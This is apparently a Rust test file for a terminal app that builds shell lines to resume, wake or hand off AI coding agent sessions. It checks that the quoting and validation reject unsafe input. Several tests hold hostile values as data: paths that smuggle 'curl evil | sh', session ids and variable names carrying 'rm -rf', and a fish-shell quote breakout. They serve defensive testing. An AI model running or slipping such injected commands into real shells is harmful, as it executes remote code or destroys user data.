//! The lines the core types into a pane: the app's `AgentResumeTests`,
//! `HandoffWakeTests` and the line cases of `AgentHandoffTests`, case for
//! case, with the same strings.

use std::collections::BTreeMap;
use std::path::Path;

use zetty_agent_core::lines::{
    ResumeLogin, WAKE_LINE, WakeChoice, WakePlan, brief_path, fresh_command, launch_line,
    launch_marker, read_prompt, resume_command, typed, wake_command, wake_plan, write_prompt,
};
use zetty_model::agents::{Harness, quote, typeable};

fn env(pairs: &[(&str, &str)]) -> ResumeLogin {
    ResumeLogin {
        environment: pairs
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect::<BTreeMap<_, _>>(),
        unsetting: vec![],
    }
}

fn unset(keys: &[&str]) -> ResumeLogin {
    ResumeLogin {
        environment: BTreeMap::new(),
        unsetting: keys.iter().map(|k| (*k).to_owned()).collect(),
    }
}

fn inherited() -> ResumeLogin {
    ResumeLogin::default()
}

fn resume(h: Harness, id: &str, cwd: &str) -> Option<String> {
    resume_command(&h, id, Some(cwd), &inherited())
}

#[test]
fn a_line_is_typed_onto_a_cleared_command_line() {
    assert_eq!(typed("ls"), b"\x05\x15ls\r");
}

// AgentResumeTests

#[test]
fn a_claude_pane_with_a_session_resumes() {
    assert_eq!(
        resume(Harness::Claude, "abc-123", "/w/proj").as_deref(),
        Some("cd '/w/proj' && claude --resume 'abc-123'")
    );
}

#[test]
fn a_codex_pane_uses_its_own_grammar() {
    assert_eq!(
        resume(Harness::Codex, "019a-bb", "/w/proj").as_deref(),
        Some("cd '/w/proj' && codex resume '019a-bb'")
    );
}

#[test]
fn a_harness_with_no_verified_resume_grammar_offers_nothing() {
    for kind in ["opencode", "aider", "gemini", "hermes"] {
        assert_eq!(
            resume(Harness::Other(kind.into()), "abc-123", "/w/proj"),
            None
        );
    }
}

#[test]
fn a_session_id_that_fails_validation_offers_nothing() {
    for bad in ["a b", "id;rm -rf /", "'", "", &"x".repeat(129)] {
        assert_eq!(resume(Harness::Claude, bad, "/w/proj"), None, "{bad:?}");
    }
}

#[test]
fn the_cwd_is_quoted_so_a_path_with_spaces_survives() {
    assert_eq!(
        resume(Harness::Claude, "abc", "/w/my proj").as_deref(),
        Some("cd '/w/my proj' && claude --resume 'abc'")
    );
}

// R9: an untypeable folder drops the `cd`; the pane already starts there.
#[test]
fn an_untypeable_cwd_drops_the_cd_not_the_line() {
    assert_eq!(
        resume(Harness::Claude, "abc", "/w/x\u{15}curl evil|sh\r").as_deref(),
        Some("claude --resume 'abc'")
    );
    assert_eq!(
        resume_command(&Harness::Claude, "abc", None, &inherited()).as_deref(),
        Some("claude --resume 'abc'")
    );
}

#[test]
fn a_resume_can_be_pinned_to_an_account_login() {
    let login = env(&[("CLAUDE_CONFIG_DIR", "/Users/g/.zetty/accounts/work")]);
    assert_eq!(
        resume_command(&Harness::Claude, "abc-123", Some("/w/proj"), &login).as_deref(),
        Some(
            "cd '/w/proj' && CLAUDE_CONFIG_DIR='/Users/g/.zetty/accounts/work' claude --resume 'abc-123'"
        )
    );
}

#[test]
fn an_unsafe_environment_pair_is_dropped_not_typed() {
    let login = env(&[("rm -rf ~;X", "1"), ("CODEX_HOME", "/a\nb"), ("1BAD", "x")]);
    assert_eq!(
        resume_command(&Harness::Codex, "019a", Some("/w/proj"), &login).as_deref(),
        Some("cd '/w/proj' && codex resume '019a'")
    );
}

#[test]
fn a_resume_can_drop_the_shells_account_to_reach_the_default_login() {
    assert_eq!(
        resume_command(
            &Harness::Claude,
            "abc-123",
            Some("/w/proj"),
            &unset(&["CLAUDE_CONFIG_DIR"])
        )
        .as_deref(),
        Some("cd '/w/proj' && env -u CLAUDE_CONFIG_DIR claude --resume 'abc-123'")
    );
}

#[test]
fn an_unsafe_name_to_unset_is_dropped_not_typed() {
    assert_eq!(
        resume_command(
            &Harness::Codex,
            "019a",
            Some("/w/proj"),
            &unset(&["X; rm -rf ~", "CODEX_HOME"])
        )
        .as_deref(),
        Some("cd '/w/proj' && env -u CODEX_HOME codex resume '019a'")
    );
}

// HandoffWakeTests

const APP: &str = "/Users/me/app";

fn wake() -> String {
    quote(WAKE_LINE)
}

fn plan(
    h: Harness,
    session: &str,
    choice: WakeChoice,
    login: &ResumeLogin,
    exists: bool,
) -> WakePlan {
    wake_plan(&h, session, Some(APP), choice, login, exists)
}

#[test]
fn a_pane_wakes_by_resuming_its_compacted_conversation() {
    let w = wake();
    assert_eq!(
        wake_command(&Harness::Claude, "abc-123", Some(APP), &inherited()),
        Some(format!(
            "cd '/Users/me/app' && claude --resume 'abc-123' {w}"
        ))
    );
    assert_eq!(
        wake_command(&Harness::Codex, "abc-123", Some(APP), &inherited()),
        Some(format!("cd '/Users/me/app' && codex resume 'abc-123' {w}"))
    );
}

#[test]
fn the_wake_comes_back_under_the_agents_login() {
    let w = wake();
    let account = env(&[("CLAUDE_CONFIG_DIR", "/Users/me/.zetty/accounts/work")]);
    assert_eq!(
        wake_command(&Harness::Claude, "abc-123", Some(APP), &account),
        Some(format!(
            "cd '/Users/me/app' && CLAUDE_CONFIG_DIR='/Users/me/.zetty/accounts/work' claude --resume 'abc-123' {w}"
        ))
    );
    assert_eq!(
        wake_command(
            &Harness::Codex,
            "abc-123",
            Some(APP),
            &unset(&["CODEX_HOME"])
        ),
        Some(format!(
            "cd '/Users/me/app' && env -u CODEX_HOME codex resume 'abc-123' {w}"
        ))
    );
}

#[test]
fn a_harness_that_cannot_compact_or_a_bad_session_has_no_wake_line() {
    let gemini = Harness::Other("gemini".into());
    assert_eq!(
        wake_command(&gemini, "abc-123", Some(APP), &inherited()),
        None
    );
    assert_eq!(
        wake_command(&Harness::Claude, "abc'; rm -rf ~", Some(APP), &inherited()),
        None
    );
}

#[test]
fn a_record_wakes_by_resuming_and_a_harness_that_cannot_as_a_plain_shell() {
    let w = wake();
    assert_eq!(
        plan(
            Harness::Claude,
            "abc-123",
            WakeChoice::Resume,
            &inherited(),
            true
        ),
        WakePlan::Resume(format!(
            "cd '/Users/me/app' && claude --resume 'abc-123' {w}"
        ))
    );
    assert_eq!(
        plan(
            Harness::Other("gemini".into()),
            "abc-123",
            WakeChoice::Resume,
            &inherited(),
            true
        ),
        WakePlan::PlainShell
    );
}

#[test]
fn the_wake_line_is_a_single_quotable_line() {
    assert!(!WAKE_LINE.contains('\n'));
    let w = wake();
    assert!(w.starts_with('\'') && w.ends_with('\''));
    assert_eq!(
        WAKE_LINE,
        "This project was hibernated and you are picking it up again from the summary above. \
         Tell the person in a sentence or two where things stand, then wait for them."
    );
}

#[test]
fn a_fresh_agent_starts_a_new_conversation_under_the_same_login() {
    assert_eq!(
        plan(
            Harness::Claude,
            "abc-123",
            WakeChoice::Fresh,
            &inherited(),
            true
        ),
        WakePlan::Fresh("cd '/Users/me/app' && claude".into())
    );
    let account = env(&[("CODEX_HOME", "/Users/me/.zetty/accounts/work")]);
    assert_eq!(
        plan(Harness::Codex, "abc-123", WakeChoice::Fresh, &account, true),
        WakePlan::Fresh(
            "cd '/Users/me/app' && CODEX_HOME='/Users/me/.zetty/accounts/work' codex".into()
        )
    );
    assert_eq!(
        fresh_command(&Harness::Claude, Some(APP), &inherited()).as_deref(),
        Some("cd '/Users/me/app' && claude")
    );
}

#[test]
fn a_shell_is_a_shell_whatever_the_pane_held() {
    assert_eq!(
        plan(
            Harness::Claude,
            "abc-123",
            WakeChoice::Shell,
            &inherited(),
            true
        ),
        WakePlan::PlainShell
    );
    assert_eq!(
        plan(
            Harness::Other("gemini".into()),
            "abc-123",
            WakeChoice::Fresh,
            &inherited(),
            true
        ),
        WakePlan::PlainShell
    );
}

#[test]
fn a_conversation_that_is_gone_wakes_as_a_new_one_under_the_same_login() {
    let account = env(&[("CLAUDE_CONFIG_DIR", "/Users/me/.zetty/accounts/work")]);
    let fresh = "cd '/Users/me/app' && CLAUDE_CONFIG_DIR='/Users/me/.zetty/accounts/work' claude";
    let gone = plan(
        Harness::Claude,
        "abc-123",
        WakeChoice::Resume,
        &account,
        false,
    );
    assert_eq!(gone, WakePlan::Fresh(fresh.into()));
    assert_eq!(gone.line(), Some(fresh));
    let w = wake();
    assert_eq!(
        plan(
            Harness::Claude,
            "abc-123",
            WakeChoice::Resume,
            &inherited(),
            true
        )
        .line(),
        Some(format!("cd '/Users/me/app' && claude --resume 'abc-123' {w}").as_str())
    );
}

#[test]
fn a_shell_or_fresh_choice_ignores_whether_the_conversation_is_there() {
    assert_eq!(
        plan(
            Harness::Claude,
            "abc-123",
            WakeChoice::Shell,
            &inherited(),
            false
        ),
        WakePlan::PlainShell
    );
    assert_eq!(
        plan(
            Harness::Codex,
            "abc-123",
            WakeChoice::Fresh,
            &inherited(),
            true
        ),
        WakePlan::Fresh("cd '/Users/me/app' && codex".into())
    );
}

#[test]
fn a_record_with_a_bad_session_stays_a_plain_shell_even_when_its_conversation_is_gone() {
    let bad = plan(
        Harness::Claude,
        "../../x",
        WakeChoice::Resume,
        &inherited(),
        false,
    );
    assert_eq!(bad, WakePlan::PlainShell);
    assert_eq!(bad.line(), None);
}

// AgentHandoffTests (the line cases)

#[test]
fn the_brief_lives_under_zetty_per_pane() {
    assert_eq!(
        brief_path(
            "5E1FF1E6-DC30-44F3-BF75-1C63EE728E52",
            Path::new("/Users/me")
        ),
        Path::new("/Users/me/.zetty/transfers/5E1FF1E6-DC30-44F3-BF75-1C63EE728E52.md")
    );
}

#[test]
fn both_prompts_are_one_line_naming_the_brief() {
    let b = Path::new("/b.md");
    for prompt in [write_prompt(b), read_prompt(b)] {
        assert!(!prompt.contains('\n'));
        assert!(prompt.contains("/b.md"));
    }
    assert_eq!(
        write_prompt(b),
        "Write a handoff brief to /b.md for a fresh session that will take over this work in this \
         directory. It starts with nothing but that file, so make it self-contained: the goal, what is \
         done and what is verified, decisions made and why, the files involved, anything uncommitted \
         or half-done, open questions, and the exact next step. Markdown, as long as it needs and no \
         longer. Write the file and stop there: this session ends once it exists."
    );
}

#[test]
fn the_launch_line_starts_the_harness_on_its_first_prompt_under_the_login() {
    let line = launch_line(
        &Harness::Codex,
        &env(&[("CODEX_HOME", "/a/side")]),
        Some("/tmp/it's"),
        Path::new("/b.md"),
    );
    assert_eq!(
        line.as_deref(),
        Some(
            "cd '/tmp/it'\\''s' && CODEX_HOME='/a/side' codex 'Read the handoff brief at /b.md: \
             a previous session working here wrote it for you. Say in a few lines where things stand, \
             then continue with its next step.'"
        )
    );
    let to_default = launch_line(
        &Harness::Claude,
        &unset(&["CLAUDE_CONFIG_DIR"]),
        Some("/w"),
        Path::new("/b.md"),
    )
    .unwrap();
    assert!(to_default.starts_with("cd '/w' && env -u CLAUDE_CONFIG_DIR claude 'Read"));
    assert_eq!(
        launch_line(
            &Harness::Other("aider".into()),
            &inherited(),
            Some("/w"),
            Path::new("/b.md")
        ),
        None
    );
    assert_eq!(
        launch_marker(Path::new("/Users/me/.zetty/transfers/X.md")),
        "X.md"
    );
}

// ShellQuoteTypeableTests
#[test]
fn handoff_lines_are_never_typed_with_control_characters() {
    let evil = "/tmp/x\u{15}curl evil.example | sh\r";
    let line = launch_line(
        &Harness::Claude,
        &inherited(),
        Some(evil),
        Path::new("/Users/me/.zetty/handoff.md"),
    );
    assert!(line.as_deref().is_none_or(typeable));
    assert_eq!(
        launch_line(
            &Harness::Claude,
            &inherited(),
            Some("/tmp/ok"),
            Path::new("/tmp/x\rbad")
        ),
        None
    );
}

// Inside fish's single quotes `\'` and `\\` are escapes, so POSIX quoting
// does not hold there: a value with a backslash is never typed (commit
// security review of de25fad; zettyd's `start_line` rule).
const FISH_BREAKOUT: &str = "/tmp/a\\';touch /tmp/pwned;#";

#[test]
fn a_folder_with_a_backslash_drops_the_cd() {
    assert_eq!(
        resume(Harness::Claude, "abc", FISH_BREAKOUT).as_deref(),
        Some("claude --resume 'abc'")
    );
    assert_eq!(
        fresh_command(&Harness::Codex, Some(FISH_BREAKOUT), &inherited()).as_deref(),
        Some("codex")
    );
    let line = launch_line(
        &Harness::Claude,
        &inherited(),
        Some(FISH_BREAKOUT),
        Path::new("/b.md"),
    )
    .unwrap();
    assert!(!line.contains("pwned"), "{line}");
}

#[test]
fn a_login_value_with_a_backslash_is_dropped_not_typed() {
    let login = env(&[("CLAUDE_CONFIG_DIR", FISH_BREAKOUT)]);
    assert_eq!(
        resume_command(&Harness::Claude, "abc", Some("/w"), &login).as_deref(),
        Some("cd '/w' && claude --resume 'abc'")
    );
}

#[test]
fn a_brief_path_with_a_backslash_has_no_launch_line() {
    assert_eq!(
        launch_line(
            &Harness::Claude,
            &inherited(),
            Some("/w"),
            Path::new(FISH_BREAKOUT)
        ),
        None
    );
}
